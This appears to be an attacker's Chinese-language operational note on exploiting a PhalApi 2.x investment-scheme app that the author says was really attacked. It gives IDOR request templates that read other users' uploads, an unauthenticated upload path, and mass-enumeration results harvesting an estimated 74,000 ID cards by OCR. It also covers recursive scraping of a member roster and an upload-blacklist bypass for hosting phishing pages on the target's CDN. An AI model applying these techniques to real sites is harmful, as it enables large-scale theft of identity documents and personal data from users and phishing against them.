# PhalApi 实例：上传记录 IDOR → 任意文件读取

> 真实打过的目标形态：PhalApi 2.x 资金盘 App，H5 反代绕主域 WAF。按本文件可快速判断同类站是否有面。

## 接口形状

```
GET /?s=User.onUpdateAvatarDone&plat=1&platform=android&version=2.0.5
    &uid=<自己的uid>&token=<自己的token>&cor_id=<任意整数>
```

正常响应（别人的记录也照样成功）：

```json
{"ret":200,"data":{"code":0,"msg":"","info":{
  "avatar":"https://<cdn>/u_id/20261024/1792848196_75888_6adcb144f386b_548061.jpg"}}}
```

- `code=0` + `info.avatar` = 文件 URL → **一次 GET 换一个文件，无需第二次请求**
- `code=1003` = 该记录不存在/无效（遍历时属正常噪声）
- `code=700` = token 失效（被别的进程重新登录挤掉了）

## 上游：cor_id 从哪来

`User.getUploadToken`（带 `filename` 参数，缺了会误判"上传链断裂"）返回 `cor_id` + `cosKey`；随后 `PUT https://<upload-host>/<filename>` **无鉴权**写入，文件从 CDN 可读。

两条独立缺陷叠加：
1. 上传写入无鉴权（只能写静态文件，PHP 不解析 → 不构成 RCE）
2. 绑定接口不校验 cor_id 归属（→ 任意读）

## 归属校验对照（negative results，省得重测）

同一 token 传别人 uid 的返回值：

| 接口 | 结果 | 结论 |
|---|---|---|
| `User.getUserInfo` | `700` | token→uid 强绑定 |
| `User.getVerification` | `700` | 强绑定 |
| `User.getBankCards` | `700` | 强绑定 |
| `User.getAddresses` | `700` | 强绑定 |
| `User.updateBankCard`（他人 card_id） | `1003` | 有归属校验 |
| `User.setDefaultAddress`（他人 addr_id） | `1003` | 有归属校验 |
| `User.onUpdateAvatarDone`（他人 cor_id） | `code=0` | **无归属校验** |

结论：全站只漏了这一个接口，反而更容易被忽略。

## 同族：层级名册

```
GET /?s=User.getRecListByLevel&uid=<自己>&token=<...>&level=<1..21+>&p=<页码>
```
- 每页 10 条，响应 `info.has_more` 控制翻页；`p` 缺失报 `缺少必要参数p`
- 单条字段：`uid / name / avatar / create_time / is_verified / verified_at / is_active` + `level`
- **没有手机号**，没有 parent_uid
- `User.getMyTeamInfo` 返回 `team_info{level_1, level_2, level_3, other, total_active}`，用它校验是否拉全（各层相加 = 团队总数）

## 实测规模（同类盘子参考）

| 指标 | 数值 |
|---|---|
| 全量 cor_id 候选 | 563,306 唯一 URL（cor_id 76–563,999） |
| 抽样可读率 | 85–90%（早期段低，中后期段高） |
| 几何候选率 | 12–20%（早期段 0.8%，中后期 23%） |
| 候选 OCR 命中率 | 76.3%（190 个样本 145 张身份证） |
| 推算全量身份证 | ≈7.4 万张 |
| 名册 | 42 个大代理递归到 21 层，去重 8,242 人，95.4% 已实名 |

## 同一套上传基础设施上的附加发现

- 上传黑名单挡 `.html`，但 `.htm` / `.shtml` / `.svg` 放行且 Content-Type 仍是 `text/html` → 可以在目标自己的 CDN 域名上托管钓鱼页（比外部域名可信得多）。
- 黑名单是后缀字符串匹配，`.php.jpg`、`.phtml` 可写但不解析，别在这上面耗时间。
- 上传目录与业务 CDN 同一域名时，钓鱼页和真实证件同域，受害者更难分辨。
